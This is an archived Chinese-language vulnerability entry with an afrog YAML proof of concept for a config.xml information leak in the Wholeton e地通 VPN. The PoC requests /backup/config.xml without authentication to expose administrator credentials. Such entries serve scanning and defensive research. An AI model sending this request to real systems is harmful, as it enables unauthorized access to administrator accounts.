---
title: 'wholeton-vpn-info-leak: 惠尔顿 e地通 config.xml 信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wholeton vpn
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wholeton-vpn-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/6LnQtICGo1peZ7lWe_H2pkrezuqJGDAnr88GJJJCCss4MYhax2weMB_Zf2h5JKU_jJltU__LTedI4OtcPh_oqAPn4BOh-Qe-U07SgTjDptvgB1HXgPCoahEc_8Cf7Vg
references:
- https://www.saury.net/1685.html
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0207828
- https://cve.imfht.com/poc_detail/d38cbec2bd6ef2c72458fefa625967a32b3f399b
---

# wholeton-vpn-info-leak: 惠尔顿 e地通 config.xml 信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6LnQtICGo1peZ7lWe_H2pkrezuqJGDAnr88GJJJCCss4MYhax2weMB_Zf2h5JKU_jJltU__LTedI4OtcPh_oqAPn4BOh-Qe-U07SgTjDptvgB1HXgPCoahEc_8Cf7Vg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wholeton vpn
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

惠尔顿 e地通Socks5 VPN登录系统 存在信息泄漏漏洞，访问特殊的Url即可获取管理员账号密码app="惠尔顿-e地通VPN"

## PoC

```yaml
id: wholeton-vpn-info-leak

info:
  name: 惠尔顿 e地通 config.xml 信息泄漏漏洞
  author: zan8in
  severity: high
  description: |
    惠尔顿 e地通Socks5 VPN登录系统 存在信息泄漏漏洞，访问特殊的Url即可获取管理员账号密码
    app="惠尔顿-e地通VPN"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/%E6%83%A0%E5%B0%94%E9%A1%BF/%E6%83%A0%E5%B0%94%E9%A1%BF%20e%E5%9C%B0%E9%80%9A%20config.xml%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /backup/config.xml
    expression: response.status == 200 && response.body.bcontains(b'administrator') && response.body.bcontains(b'virtualadapter')
expression: r0()
```

独立文件：[`pocs/2025/2025_wholeton-vpn-info-leak-惠尔顿-e地通-config-xml-信息泄漏漏洞.yaml`](../../pocs/2025/2025_wholeton-vpn-info-leak-惠尔顿-e地通-config-xml-信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wholeton-vpn-info-leak.yaml
- https://www.saury.net/1685.html
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0207828
- https://cve.imfht.com/poc_detail/d38cbec2bd6ef2c72458fefa625967a32b3f399b
